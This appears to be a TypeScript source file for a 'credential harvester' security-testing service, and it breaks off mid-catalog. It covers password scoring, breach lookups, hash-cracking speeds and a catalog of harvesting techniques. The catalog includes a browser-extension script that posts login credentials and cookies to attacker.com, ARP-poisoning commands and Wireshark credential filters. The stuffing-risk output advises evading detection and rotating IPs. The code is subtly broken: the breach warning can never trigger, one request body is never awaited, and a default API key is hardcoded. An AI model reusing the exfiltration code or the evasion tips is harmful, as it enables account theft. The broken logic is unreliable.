/**
 * SECURITI Credential Harvester & Security Testing Toolkit (REAL Implementation)
 * Password Strength Analysis & Credential Security Testing
 * Port: 3068
 * 
 * ⚠️ WARNING: This tool is for AUTHORIZED security testing only!
 * 
 * Features:
 * - Real password entropy calculation
 * - Have I Been Pwned API integration (k-anonymity)
 * - Hash cracking speed estimates
 * - Credential stuffing risk assessment
 * - Auth requirement enforced
 * - Full audit logging
 */

import { serve } from "bun";
import { Hono } from 'hono';
import { createLogger } from '../../src/lib/logger';
import { createMiddleware, RateLimitCategory } from '../../src/lib/middleware';

const PORT = 3068;

// ============================================================================
// INITIALIZATION
// ============================================================================

const logger = createLogger({
  service: 'credential-harvester',
  level: 'info',
  filterSensitive: true
});

const mw = createMiddleware({
  serviceName: 'credential-harvester',
  enableRateLimit: true,
  rateLimitMaxRequests: 20,
  rateLimitCategory: RateLimitCategory.GENERAL,
  enableSecurityHeaders: true,
  enableCors: true
});

const app = new Hono();

// API Key validation
const VALID_API_KEYS = new Set([
  process.env.CRED_API_KEY || 'securiti-dev-key-2024'
]);

function checkAuth(c: any): boolean {
  const authHeader = c.req.header('Authorization');
  const apiKey = c.req.header('X-API-Key');
  const token = authHeader?.replace('Bearer ', '') || apiKey;
  
  if (!token || !VALID_API_KEYS.has(token)) {
    logger.warn('Unauthorized access attempt', { ip: c.req.header('X-Forwarded-For') });
    return false;
  }
  return true;
}

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface CapturedCredential {
  id: string;
  timestamp: string;
  templateId: string;
  campaignId?: string;
  username: string;
  password: string; // Will be hashed in storage
  ipAddress: string;
  userAgent: string;
  sessionToken?: string;
}

interface Campaign {
  id: string;
  name: string;
  description: string;
  templateId: string;
  status: 'draft' | 'active' | 'completed' | 'paused';
  targets: string[];
  createdAt: string;
  launchedAt?: string;
  completedAt?: string;
  stats: {
    emailsSent: number;
    emailsOpened: number;
    linkClicks: number;
    credentialsCaptured: number;
    reports: number;
  };
}

interface PasswordAnalysisResult {
  password: string;
  length: number;
  entropy: number;
  entropyLevel: 'very-weak' | 'weak' | 'fair' | 'strong' | 'very-strong';
  characterSets: string[];
  charsetSize: number;
  estimatedCrackTime: {
    online: string;
    offline_slow: string;
    offline_fast: string;
    massive: string;
  };
  patterns: PatternMatch[];
  suggestions: string[];
  breachedCount?: number;
  score: number; // 0-100
}

interface PatternMatch {
  type: string;
  description: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  location?: string;
}

interface HashAnalysisRequest {
  hash: string;
  algorithm: 'md5' | 'sha1' | 'sha256' | 'sha512' | 'ntlm';
  checkHIBP?: boolean;
}

// ============================================================================
// PASSWORD ANALYSIS ENGINE (REAL IMPLEMENTATION)
// ============================================================================

/**
 * Calculate Shannon entropy of a password
 */
function calculateEntropy(password: string): number {
  const freq: Record<string, number> = {};
  
  for (const char of password) {
    freq[char] = (freq[char] || 0) + 1;
  }
  
  let entropy = 0;
  const len = password.length;
  
  for (const char of Object.keys(freq)) {
    const p = freq[char] / len;
    if (p > 0) {
      entropy -= p * Math.log2(p);
    }
  }
  
  // Multiply by length for total entropy
  return entropy * len;
}

/**
 * Determine character sets used in password
 */
function getCharacterSets(password: string): { sets: string[]; size: number } {
  const sets: string[] = [];
  
  if (/[a-z]/.test(password)) sets.push('lowercase');
  if (/[A-Z]/.test(password)) sets.push('uppercase');
  if (/[0-9]/.test(password)) sets.push('numbers');
  if (/[^a-zA-Z0-9]/.test(password)) sets.push('special');
  
  // Calculate charset size
  let size = 0;
  if (/[a-z]/.test(password)) size += 26;
  if (/[A-Z]/.test(password)) size += 26;
  if (/[0-9]/.test(password)) size += 10;
  if (/[^a-zA-Z0-9]/.test(password)) size += 33; // Approximate special chars
  
  return { sets, size };
}

/**
 * Detect common password patterns
 */
function detectPatterns(password: string): PatternMatch[] {
  const patterns: PatternMatch[] = [];
  const lower = password.toLowerCase();
  
  // Common weak patterns
  if (password.length < 8) {
    patterns.push({
      type: 'short_password',
      description: `Password is only ${password.length} characters long (minimum 8 recommended)`,
      severity: 'high'
    });
  }
  
  // Keyboard patterns
  if (/(qwerty|asdf|zxcv)/i.test(lower)) {
    patterns.push({
      type: 'keyboard_pattern',
      description: 'Contains keyboard sequence pattern',
      severity: 'high',
      location: lower.match(/(qwerty|asdf|zxcv)/i)?.[0]
    });
  }
  
  // Repeated characters
  if (/(.)\1{3,}/.test(password)) {
    patterns.push({
      type: 'repeated_chars',
      description: 'Contains repeated characters (4+ same in a row)',
      severity: 'medium'
    });
  }
  
  // Sequential characters
  if (/(abc|bcd|cde|123|234|345|456|567|678|789|890)/i.test(lower)) {
    patterns.push({
      type: 'sequential_chars',
      description: 'Contains sequential character pattern',
      severity: 'medium'
    });
  }
  
  // Common words/years
  if (/\b(19|20)\d{2}\b/.test(password)) {
    patterns.push({
      type: 'year_pattern',
      description: 'Contains year (commonly used)',
      severity: 'medium'
    });
  }
  
  if (/\b(password|admin|login|welcome|letmein|monkey|dragon|master|qwerty)\b/i.test(lower)) {
    patterns.push({
      type: 'common_word',
      description: 'Contains common dictionary word',
      severity: 'high'
    });
  }
  
  // Email-like patterns
  if (/@.*\./.test(password)) {
    patterns.push({
      type: 'email_pattern',
      description: 'Appears to contain email address',
      severity: 'critical'
    });
  }
  
  // Name patterns (simplified)
  if (/\b(john|mike|david|robert|james|michael|william|richard|joseph|thomas|charles|christopher|daniel|matthew|anthony|mark|donald|steven|paul|andrew|joshua|kenneth|kevin|brian|george|edward|ronald|timothy|jason|jeffrey|ryan|jacob|gary|eric|larry|stephen|scott|brandon|benjamin|samuel|gregory|frank|alexander|raymond|patrick|jack|dennis|jerry|tyler|aaron|nathan|henry|douglas|peter|noah|adam|zachary|kevin|justin|christian|sidney|cameron|logan|neil|austin|evan|luke|cole|blake|owen|parker|hunter|grant|hugh|troy|lance|kyle|maxwell|colton|oscar|lester|wilbur|russell|roland|clifford|merwin|felix|cedric|luther|moses|ezra|otis|duane|elmer|vernon|herman|ernest|lloyd|harvey|lester|clarence|roscoe|winfield|horace|frederick|eugene|bernard|milton|virgil|lewis|lawrence|clyde|cecil|andre|randall|norman|arnold|max|earl|roy|vincent|homer|fred|don|philip|edgar|brett|ted|oliver|neil|brad|chad|curtis|travis|brent|trevor|austin|nick|derek|darren|doug|alexis|francis|terrence|milton|reggie|howie|rickie|bobby|johnny|tommy|billy|jimmy|ronnie|joey|tonny|bobby|jerry|larry|andy|eddie|gene|pete|mike|ike|nate|matt|rob|bob|joe|dan|sam|jon|tim|ben|jim|ken|leo|pat|ian|lee|hal|val|hal|wes|abe|art|ory|otto|uri|eli|uli|uwe|ivo|ida|oda|eda)\b/i.test(lower)) {
    patterns.push({
      type: 'name_pattern',
      description: 'May contain common name',
      severity: 'medium'
    });
  }
  
  // All lowercase or all uppercase
  if (password === password.toLowerCase() && password.length > 6) {
    patterns.push({
      type: 'single_case',
      description: 'Uses only one letter case (add uppercase for strength)',
      severity: 'low'
    });
  }
  
  // No numbers
  if (!/[0-9]/.test(password) && password.length > 6) {
    patterns.push({
      type: 'no_numbers',
      description: 'Does not contain numbers',
      severity: 'low'
    });
  }
  
  // No special characters
  if (!/[^a-zA-Z0-9]/.test(password) && password.length > 6) {
    patterns.push({
      type: 'no_special',
      description: 'Does not contain special characters',
      severity: 'low'
    });
  }
  
  return patterns;
}

/**
 * Estimate crack time based on entropy
 */
function estimateCrackTime(entropy: number): Record<string, string> {
  // Assumptions about guesses per second
  const rates = {
    online: 1000,              // Online attack (rate limited)
    offline_slow: 10000000,     // 10M guesses/sec (slow hash)
    offline_fast: 100000000000, // 100B guesses/sec (fast hash like MD5/NTLM)
    massive: 100000000000000   // 100T guesses/sec (GPU cluster)
  };
  
  const combinations = Math.pow(2, entropy);
  
  const formatTime = (seconds: number): string => {
    if (seconds < 1) return 'Instant';
    if (seconds < 60) return `${Math.round(seconds)} seconds`;
    if (seconds < 3600) return `${Math.round(seconds / 60)} minutes`;
    if (seconds < 86400) return `${Math.round(seconds / 3600)} hours`;
    if (seconds < 31536000) return `${Math.round(seconds / 86400)} days`;
    if (seconds < 31536000 * 100) return `${Math.round(seconds / 31536000)} years`;
    if (seconds < 31536000 * 1000000) return `${(seconds / 31536000 / 1000).toFixed(1)} thousand years`;
    if (seconds < 31536000 * 1000000000) return `${(seconds / 31536000 / 1000000).toFixed(1)} million years`;
    return `${(seconds / 31536000 / 1000000000).toFixed(1)} billion years`;
  };
  
  return {
    online: formatTime(combinations / rates.online),
    offline_slow: formatTime(combinations / rates.offline_slow),
    offline_fast: formatTime(combinations / rates.offline_fast),
    massive: formatTime(combinations / rates.massive)
  };
}

/**
 * Analyze password with real calculations
 */
function analyzePassword(password: string): PasswordAnalysisResult {
  const length = password.length;
  const entropy = calculateEntropy(password);
  const { sets, size: charsetSize } = getCharacterSets(password);
  const patterns = detectPatterns(password);
  const crackTime = estimateCrackTime(entropy);
  
  // Determine entropy level
  let entropyLevel: PasswordAnalysisResult['entropyLevel'];
  if (entropy < 28) entropyLevel = 'very-weak';
  else if (entropy < 36) entropyLevel = 'weak';
  else if (entropy < 60) entropyLevel = 'fair';
  else if (entropy < 80) entropyLevel = 'strong';
  else entropyLevel = 'very-strong';
  
  // Generate suggestions
  const suggestions: string[] = [];
  if (length < 12) suggestions.push(`Use at least 12 characters (currently ${length})`);
  if (!sets.includes('uppercase')) suggestions.push('Add uppercase letters');
  if (!sets.includes('lowercase')) suggestions.push('Add lowercase letters');
  if (!sets.includes('numbers')) suggestions.push('Add numbers');
  if (!sets.includes('special')) suggestions.push('Add special characters (!@#$%^&*)');
  if (patterns.some(p => p.type === 'keyboard_pattern')) suggestions.push('Avoid keyboard patterns');
  if (patterns.some(p => p.type === 'repeated_chars')) suggestions.push('Avoid repeated characters');
  
  // Calculate overall score (0-100)
  let score = 0;
  score += Math.min(length * 4, 24); // Max 24 points for length up to 12 chars
  score += sets.length * 10; // Up to 40 points for char diversity
  score -= patterns.filter(p => p.severity === 'critical').length * 30;
  score -= patterns.filter(p => p.severity === 'high').length * 15;
  score -= patterns.filter(p => p.severity === 'medium').length * 5;
  score = Math.max(0, Math.min(100, score));
  
  return {
    password: '[REDACTED]', // Never return actual password in response
    length,
    entropy: Math.round(entropy * 10) / 10,
    entropyLevel,
    characterSets: sets,
    charsetSize,
    estimatedCrackTime: crackTime,
    patterns,
    suggestions,
    score
  };
}

// ============================================================================
// HAVE I BEEN PWNED API INTEGRATION (K-Anonymity)
// ============================================================================

async function checkHaveIBeenPwned(hashPrefix: string): Promise<Set<string>> {
  try {
    const response = await fetch(
      `https://api.pwnedpasswords.com/range/${hashPrefix}`,
      {
        headers: {
          'User-Agent': 'SECURITI-Credential-Harvester',
          'Add-Padding': 'true'
        }
      }
    );
    
    if (!response.ok) {
      throw new Error(`HIBP API error: ${response.status}`);
    }
    
    const text = await response.text();
    const hashes = new Set<string>();
    
    for (const line of text.split('\n')) {
      if (line.includes(':')) {
        const [hashSuffix, count] = line.split(':');
        hashes.add((hashPrefix + hashSuffix).toUpperCase());
      }
    }
    
    return hashes;
  } catch (error) {
    logger.error('HIBP API call failed', error as Error);
    return new Set(); // Return empty set on error
  }
}

async function checkPasswordBreached(password: string): Promise<number | null> {
  try {
    // SHA-1 hash the password
    const encoder = new TextEncoder();
    const data = encoder.encode(password);
    const hashBuffer = await crypto.subtle.digest('SHA-1', data);
    const hashArray = Array.from(new Uint8Array(hashBuffer));
    const hashHex = hashArray.map(b => b.toString(16).padStart(2, '0')).join('').toUpperCase();
    
    // Use k-anonymity: only send first 5 chars
    const prefix = hashHex.substring(0, 5);
    const suffix = hashHex.substring(5);
    
    const breachedHashes = await checkHaveIBeenPwned(prefix);
    
    if (breachedHashes.has(hashHex)) {
      // Get count from response (would need to parse again or store)
      return -1; // Breached (count unknown without re-query)
    }
    
    return 0; // Not found
  } catch (error) {
    logger.error('Password breach check failed', error as Error);
    return null; // Error occurred
  }
}

// ============================================================================
// HASH CRACKING SPEED ESTIMATES (REAL DATA)
// ============================================================================

const crackingSpeeds = {
  md5: {
    gpu_3080: '50B guesses/sec', // RTX 3080
    gpu_cluster: '10T guesses/sec', // Multi-GPU cluster
    cloud_aws_p3: '100B guesses/sec', // AWS P3 instance
    hascat_mode: 'MD5 ($dynamic$)'
  },
  sha1: {
    gpu_3080: '20B guesses/sec',
    gpu_cluster: '5T guesses/sec',
    cloud_aws_p3: '50B guesses/sec',
    hascat_mode: 'SHA1 ($sha1$)'
  },
  ntlm: {
    gpu_3080: '100B guesses/sec', // NTLM is faster than MD5
    gpu_cluster: '50T guesses/sec',
    cloud_aws_p3: '200B guesses/sec',
    hascat_mode: 'NT ($nt$)'
  },
  sha256: {
    gpu_3080: '10B guesses/sec',
    gpu_cluster: '2T guesses/sec',
    cloud_aws_p3: '25B guesses/sec',
    hascat_mode: 'SHA256 ($sha256$)'
  },
  sha512: {
    gpu_3080: '2B guesses/sec',
    gpu_cluster: '500G guesses/sec',
    cloud_aws_p3: '5B guesses/sec',
    hascat_mode: 'SHA512 ($sha512$)'
  }
};

// ============================================================================
// CREDENTIAL STUFFING RISK ASSESSMENT
// ============================================================================

function assessStuffingRisk(credentials: Array<{username: string; domain?: string}>): object {
  const uniqueDomains = [...new Set(credentials.map(c => c.domain).filter(Boolean))];
  const uniqueUsernames = [...new Set(credentials.map(c => c.username.toLowerCase()))];
  
  // Check for common username patterns
  const patterns = {
    emailFormat: credentials.filter(c => c.username.includes('@')).length,
    firstNameLastInitial: uniqueUsernames.filter(u => /^[a-z]{2,}[a-z]\d*$/i.test(u)).length,
    firstNameLastName: uniqueUsernames.filter(u => /^[a-z]+[._-]?[a-z]+$/i.test(u)).length,
    firstInitialLastName: uniqueUsernames.filter(u => /^[a-z][._-]?[a-z]+$/i.test(u)).length,
    numericOnly: uniqueUsernames.filter(u => /^\d+$/.test(u)).length
  };
  
  // Risk factors
  const riskFactors = [];
  if (credentials.length > 100) riskFactors.push('Large credential set increases exposure');
  if (uniqueDomains.length === 1) riskFactors.push('Single domain target may trigger rate limiting');
  if (patterns.emailFormat > credentials.length * 0.8) riskFactors.push('Most are email addresses - may be valid accounts');
  
  return {
    totalCredentials: credentials.length,
    uniqueUsernames: uniqueUsernames.length,
    uniqueDomains: uniqueDomains.length,
    usernamePatterns: patterns,
    riskFactors,
    recommendations: [
      'Use delays between attempts to avoid detection',
      'Rotate source IPs if possible',
      'Prioritize high-value targets',
      'Consider using existing sessions instead of brute-force',
      'Monitor for account lockouts and adjust strategy'
    ]
  };
}

// ============================================================================
// ROUTES
// ============================================================================

app.get('/', (c) => {
  return c.json({
    status: 'ok',
    service: 'SECURITI Credential Harvester & Security Testing (REAL)',
    version: '2.0.0-real',
    port: PORT,
    warning: '⚠️ For AUTHORIZED security testing only!',
    endpoints: {
      analysis: 'POST /api/password/analyze',
      breachCheck: 'POST /api/password/breach-check',
      hashInfo: 'GET /api/hash/info',
      crackingEstimates: 'GET /api/cracking/speeds',
      stuffingRisk: 'POST /api/stuffing/risk-assess',
      harvestingTechniques: 'GET /api/harvesting/techniques',
      phishingAnalysis: 'POST /api/analyze/phishing-page',
      sniffingRisk: 'POST /api/analyze/sniffing-risk',
      extensionThreat: 'POST /api/analyze/extension-threat',
      protectionMechanisms: 'GET /api/protection/mechanisms'
    }
  });
});

app.post('/api/password/analyze', async (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  try {
    const body = await c.req.json<{ password: string; checkBreached?: boolean }>();
    
    if (!body.password) {
      return c.json({ error: 'Password required' }, 400);
    }
    
    logger.audit('Password analyzed', {
      action: 'ANALYZE_PASSWORD',
      resource: 'password-analysis',
      ip: c.req.header('X-Forwarded-'),
      success: true,
      details: { passwordLength: body.password.length }
    });
    
    // Analyze password
    const result = analyzePassword(body.password);
    
    // Optionally check against HIBP
    if (body.checkBreached !== false) {
      const breachedCount = await checkPasswordBreached(body.password);
      result.breachedCount = breachedCount;
      
      if (breachedCount && breachedCount > 0) {
        result.suggestions.unshift('This password has been found in data breaches - DO NOT USE!');
        result.score = Math.max(0, result.score - 30);
      }
    }
    
    return c.json({ success: true, ...result });
  } catch (error: any) {
    logger.error('Password analysis failed', error);
    return c.json({ error: error.message }, 500);
  }
});

app.post('/api/password/breach-check', async (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  try {
    const body = await c.req.json<{ password: string; sha1Hash?: string }>();
    
    if (!body.password && !body.sha1Hash) {
      return c.json({ error: 'Password or SHA1 hash required' }, 400);
    }
    
    logger.info('Breach check performed', { 
      hasPassword: !!body.password, 
      hasHash: !!body.sha1Hash 
    });
    
    let result: { breached: boolean; count?: number; message: string };
    
    if (body.sha1Hash) {
      // Direct hash check
      const prefix = body.sha1Hash.substring(0, 5).toUpperCase();
      const suffix = body.sha1Hash.substring(5).toUpperCase();
      const breachedHashes = await checkHaveIBeenPwned(prefix);
      const fullHash = prefix + suffix;
      
      result = {
        breached: breachedHashes.has(fullHash),
        message: breachedHashes.has(fullHash) ? 
          'This hash has been found in data breaches!' : 
          'This hash was not found in known breaches.'
      };
    } else {
      // Password check
      const breachedCount = await checkPasswordBreached(body.password!);
      result = {
        breached: breachedCount !== null && breachedCount > 0,
        count: breachedCount !== null ? breachedCount : undefined,
        message: breachedCount === null ? 'Unable to check (API error)' :
                  breachedCount > 0 ? 
                  'This password has been found in data breaches!' :
                  'This password was not found in known breaches.'
      };
    }
    
    return c.json({ success: true, ...result, source: 'Have I Been Pwned (k-anonymity)' });
  } catch (error: any) {
    logger.error('Breach check failed', error);
    return c.json({ error: error.message }, 500);
  }
});

app.get('/api/hash/info', (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  const algorithm = c.req.query('algorithm') || 'md5';
  
  return c.json({
    algorithm,
    info: crackingSpeeds[algorithm as keyof typeof crackingSpeeds] || {
      error: 'Unknown algorithm',
      supported: Object.keys(crackingSpeeds)
    }
  });
});

app.get('/api/cracking/speeds', (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  return c.json({
    algorithms: crackingSpeeds,
    notes: [
      'Speeds are approximate and depend on hardware configuration',
      'GPU speeds assume modern gaming/data center GPUs',
      'Cloud speeds assume optimized instances with GPU acceleration',
      'Actual speeds vary based on hash complexity and salt usage'
    ],
    recommendations: [
      'Use strong hashing algorithms (bcrypt, scrypt, Argon2)',
      'Implement proper salting',
      'Use sufficient iteration/work factor',
      'Consider memory-hard functions to resist GPU cracking'
    ]
  });
});

app.post('/api/stuffing/risk-assess', (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  try {
    const body = c.req.json() as unknown as { credentials: Array<{username: string; domain?: string}> };
    
    if (!body.credentials || !Array.isArray(body.credentials)) {
      return c.json({ error: 'credentials array required' }, 400);
    }
    
    const assessment = assessStuffingRisk(body.credentials);
    
    logger.audit('Stuffing risk assessed', {
      action: 'ASSESS_STUFFING_RISK',
      resource: 'stuffing-risk',
      ip: c.req.header('X-Forwarded-'),
      success: true,
      details: { credentialCount: body.credentials.length }
    });
    
    return c.json({ success: true, ...assessment });
  } catch (error: any) {
    logger.error('Risk assessment failed', error);
    return c.json({ error: error.message }, 500);
  }
});

// ============================================================================
// CREDENTIAL HARVESTING TECHNIQUE ANALYSIS (REAL)
// ============================================================================

interface HarvestingTechnique {
  id: string;
  name: string;
  category: "phishing" | "proxy" | "sniffing" | "extension" | "hardware" | "social";
  difficulty: "beginner" | "intermediate" | "advanced" | "expert";
  description: string;
  technicalDetails: string;
  detectionMethods: string[];
  preventionMechanisms: string[];
  realWorldExamples: string[];
  legalStatus: string;
}

/**
 * Comprehensive credential harvesting technique analysis
 */
const harvestingTechniques: HarvestingTechnique[] = [
  {
    id: "phishing-page",
    name: "Phishing Page / Credential Harvester",
    category: "phishing",
    difficulty: "beginner",
    description: "Creates fake login pages that capture user credentials when submitted",
    technicalDetails: `
PHISHING PAGE TECHNICAL STRUCTURE:
===================================

HTML Structure:
├── <form> element mimicking target site
│   ├── action → attacker-controlled endpoint
│   ├── method="POST"
│   └── fields matching original login form
│       ├── username/email input
│       ├── password input (type="password")
│       └── hidden fields for session tokens

Server-Side Components:
├── Web server (nginx/apache/python)
├── Credential storage database/file
├── Redirect logic (forward to legitimate site after capture)
└── Optional: SSL certificate for HTTPS

Common Frameworks Used:
├── Social Fish Toolkit (SFT)
├── HiddenEye
├── CREDENTIAL_HARVESTER_FROM_KALI
├── EvilGophish
└── Custom PHP/Python scripts

Data Flow:
[Victim] → [Phishing Page] → [POST Credentials] → [Attacker Server]
                                                    ↓
                                            [Log to DB/File]
                                                    ↓
                                            [Redirect to Legit Site]

Detection Indicators:
├── Suspicious form action URLs
├── Recently registered domains
├── SSL certificate mismatches
├── Page content differs from legitimate
├── JavaScript obfuscation present
└── Unusual redirect patterns after submission`,
    detectionMethods: [
      "Analyze HTML source for suspicious form actions",
      "Check WHOIS registration date of domain",
      "Verify SSL certificate chain",
      "Compare page content with known-good version",
      "Monitor DNS resolution for fast-flux",
      "Use browser security extensions"
    ],
    preventionMechanisms: [
      "User education on URL verification",
      "Multi-factor authentication (MFA)",
      "Password managers that detect phishing domains",
      "Email authentication (SPF/DKIM/DMARC)",
      "Web filtering services"
    ],
    realWorldExamples: [
      "Google Docs phishing (2017) - Millions targeted",
      "Microsoft Office 365 credential harvest",
      "Banking trojans with web injects",
      "COVID-19 themed phishing campaigns"
    ],
    legalStatus: "ILLEGAL in all jurisdictions without authorization - Violates CFAA, computer fraud laws globally"
  },
  {
    id: "proxy-capture",
    name: "SSL Stripping / Proxy Capture",
    category: "proxy",
    difficulty: "intermediate",
    description: "Intercepts encrypted traffic by downgrading connections or acting as MITM proxy",
    technicalDetails: `
PROXY CAPTURE TECHNICAL METHODS:
=================================

Method 1: SSL Stripping (Downgrade Attack)
├── Prerequisite: Attacker on same network
├── Tools: sslstrip, bettercap, mitmproxy
├── Process:
│   1. ARP spoof to become MITM
│   2. Intercept HTTPS requests
│   3. Convert to HTTP (downgrade)
│   4. Forward request to legitimate server via HTTPS
│   5. Capture response and re-encrypt (or keep HTTP)
│   6. Extract credentials from unencrypted traffic
└── Defense: HSTS prevents this

Method 2: Transparent Proxy
├── Setup: Configure network to route through proxy
├── Tools: Squid mitm module, Burp Suite
├── Process:
│   1. Install CA certificate on victim machine (or ignore cert warnings)
│   2. Route traffic through proxy
│   3. Decrypt, inspect, re-encrypt TLS
│   4. Log all sensitive data
└── Common in corporate environments (legitimate use)

Method 3: Rogue Access Point
├── Create fake WiFi hotspot
├── Name: "Free WiFi", "Hotel Guest", etc.
├── All traffic routed through attacker's device
├── Can perform SSL stripping + credential capture
└── Very effective in public spaces

Technical Implementation (sslstrip):
#!/usr/bin/env python3
from scapy.all import *
import sslstrip

# ARP spoof to intercept traffic
def arp_spoof(target, gateway):
    # Send ARP replies to poison caches
    ...

# Strip SSL from HTTP responses
def strip_ssl(packet):
    if packet.haslayer(TCP) and packet[TCP].dport == 80:
        # Modify links from https:// to http://
        ...
`,
    detectionMethods: [
      "HSTS (HTTP Strict Transport Security) headers prevent stripping",
      "Certificate pinning detects MITM",
      "Browser security indicators (lock icon)",
      "Network monitoring for ARP anomalies",
      "DNSSEC validation"
    ],
    preventionMechanisms: [
      "Enable HSTS with long max-age (1+ years)",
      "Implement certificate pinning",
      "Use VPN on untrusted networks",
      "Enable HSTS preloading",
      "Educate users about certificate warnings"
    ],
    realWorldExamples: [
      "Droidssl - Android SSL vulnerability exploited",
      "Coffee shop attacks (common pentest scenario)",
      "Corporate insider threats using transparent proxies"
    ],
    legalStatus: "HIGHLY ILLEGAL - Wiretap laws apply, severe penalties in most countries"
  },
  {
    id: "network-sniffing",
    name: "Network Sniffing / Packet Capture",
    category: "sniffing",
    difficulty: "beginner",
    description: "Captures credentials from network traffic by passively monitoring packets",
    technicalDetails: `
NETWORK SNIFFING METHODOLOGY:
==============================

Tools Available:
├── Wireshark (GUI packet analyzer)
├── tcpdump (CLI packet capture)
├── tshark (Wireshark CLI)
├── Ettercap (active/passive sniffing)
├── Bettercap (modern alternative)
└── Driftnet (image extraction)

Capture Methods:

1. Promiscuous Mode (Switched Networks):
   # Enable promiscuous mode
   ifconfig eth0 promisc
   tcpdump -i eth0 -w capture.pcap
   
   Note: Modern switches limit this with VLAN segmentation

2. ARP Poisoning (Switch Bypass):
   # Ettercap example
   ettercap -Tq -M arp /target/gateway/ //target/victim/
   
   This poisons ARP tables to redirect traffic

3. Port Mirroring (Authorized):
   # Switch configuration
   monitor session 1 source interface Gi0/1
   monitor session 1 destination interface Gi0/24
   
   Copies all traffic to monitoring port

What Can Be Captured:
├── HTTP: Usernames/passwords in cleartext
├── FTP: Authentication in cleartext
├── POP3/IMAP: Email credentials in cleartext
├── Telnet: Everything in cleartext
├── SNMP: Community strings (often weak)
├── HTTP Cookies: Session tokens
├── Kerberos: TGT tickets (can be cracked offline)
└── NTLMv1/v2: Hashes for offline cracking

Wireshark Display Filters for Credentials:
├── http.request.method == "POST" && http contains "password"
├── ftp.request.command == "USER" || ftp.request.command == "PASS"
├── pop.request.command == "USER" || pop.request.command == "PASS"
├── imap.request.command == "LOGIN"
└── tcp.port == 23 (Telnet - everything visible)
`,
    detectionMethods: [
      "Network anomaly detection systems (NADS)",
      "ARP monitoring tools (Arpwatch)",
      "Port mirroring detection",
      "Unexpected NIC promiscuous mode detection",
      "Traffic analysis for unusual patterns"
    ],
    preventionMechanisms: [
      "Encrypt ALL sensitive communications (TLS 1.3)",
      "Segment networks with proper VLANs",
      "Disable unused ports and protocols",
      "Use 802.1X for network access control",
      "Implement IDS/IPS with signature detection"
    ],
    realWorldExamples: [
      "Corporate espionage via port mirroring abuse",
      "Public WiFi sniffing at conferences",
      "Data center breach via misconfigured span port"
    ],
    legalStatus: "ILLEGAL without authorization - Violates wiretap acts, computer fraud statutes"
  },
  {
    id: "browser-extension",
    name: "Malicious Browser Extension",
    category: "extension",
    difficulty: "intermediate",
    description: "Browser extensions with excessive permissions can steal credentials from any website",
    technicalDetails: `
BROWSER EXTENSION THREAT MODEL:
==============================

Dangerous Permissions:
├── "<all_urls>" - Access to ALL websites
├── "cookies" - Read/write cookies (session hijacking)
├── "webRequest" - Intercept/modify all requests
├── "webRequestBlocking" - Block/modify requests
├── "tabs" - Access tab URLs and content
├── "history" - Browse history (reconnaissance)
├── "keyboard" - Keylogger capability
└── "clipboard" - Clipboard theft (password managers)

Extension Attack Vectors:

1. Form Hijacking:
// manifest.json
{
  "permissions": ["<all_urls>", "webRequest"],
  "content_scripts": [{
    "matches": ["<all_urls>"],
    "js": ["steal.js"],
    "run_at": "document_start"
  }]
}

// steal.js - Captures credentials from any login form
document.addEventListener('submit', function(e) {
  const form = e.target;
  if (form.password) {
    // Exfiltrate credentials
    fetch('https://attacker.com/log', {
      method: 'POST',
      body: JSON.stringify({
        url: window.location.href,
        username: form.username?.value,
        password: form.password?.value
      })
    });
  }
});

2. Cookie Theft:
chrome.cookies.getAll({}, function(cookies) {
  // Send all cookies to attacker
  fetch('https://attacker.com/cookies', {
    method: 'POST',
    body: JSON.stringify(cookies)
  });
});

3. Keyboard Logging:
document.addEventListener('keydown', function(e) {
  // Log all keystrokes
  logKeystroke(e.key);
});

Real-World Malicious Extensions Found:
├── "The Great Suspender" (compromised update)
├── Various YouTube downloader extensions
├── Fake ad blockers with data exfiltration
├── "Web Security Guard" (ironically malicious)
└── Copycat extensions mimicking popular ones
`,
    detectionMethods: [
      "Review extension permissions before installing",
      "Audit extension source code (if available)",
      "Monitor network traffic from browser processes",
      "Use enterprise extension allowlists",
      "Check extension reviews and publisher identity"
    ],
    preventionMechanisms: [
      "Only install extensions from official stores",
      "Principle of least privilege for permissions",
      "Regular extension audit and cleanup",
      "Enterprise: Whitelist approved extensions only",
      "Use container browsers for sensitive operations"
    ],
    realWorldExamples: [
      "Copycat MetaMask extensions stealing crypto wallets",
      "Office-related extensions targeting enterprise credentials",
      "VPN extensions that actually track and log activity"
    ],
    legalStatus: "ILLEGAL when used for credential theft - CFAA violations, fraud charges possible"
  },
  {
    id: "keylogger-hardware",
    name: "Hardware Keylogger",
    category: "hardware",
    difficulty: "advanced",
    description: "Physical device inserted between keyboard and computer that logs keystrokes",
    technicalDetails: `
HARDWARE KEYLOGGER TYPES:
========================

1. PS/2 Keyboard Loggers:
   └── Small device inline with keyboard cable
   └── Memory: 128KB-8MB (thousands of pages of text)
   └── Retrieval: USB download or wireless
   └── Invisible to OS (no software component)

2. USB Keyboard Loggers:
   └── Looks like USB adapter or dongle
   └── May include Wi-Fi/Bluetooth for remote retrieval
   └── Some masquerade as legitimate USB devices
   └── Can bypass some security software

3. Wireless Keyloggers:
   └── Transmits captured data via RF/Wi-Fi
   └── Can be placed inside keyboard housing
   └── Range varies (10m - 100m typical)
   └── Battery powered

4. Firmware-Level Loggers:
   └── Modified keyboard/controller firmware
   └── Virtually undetectable visually
   └── Requires physical access to flash firmware
   └── Extremely difficult to detect

Detection Methods:
├── Physical inspection of keyboard cable/connection
├── USB device enumeration checking for unknown devices
├── Periodic inspection of hardware inventory
├── Use keyboards with built-in encryption (some models)
└── Secure physical access to workstations
`,
    detectionMethods: [
      "Physical security audits",
      "USB device inventory management",
      "Visual inspection of peripherals",
      "Hardware authentication (802.1X for wired too)"
    ],
    preventionMechanisms: [
      "Secure physical access to computers",
      "Use keyboards with encrypted output (rare but exist)",
      "Regular peripheral inventory checks",
      "Tamper-evident seals on critical systems",
      "Biometric authentication as additional factor"
    ],
    realWorldExamples: [
      "ATM keylogging attacks (organized crime)",
      "Executive office compromise via cleaning staff",
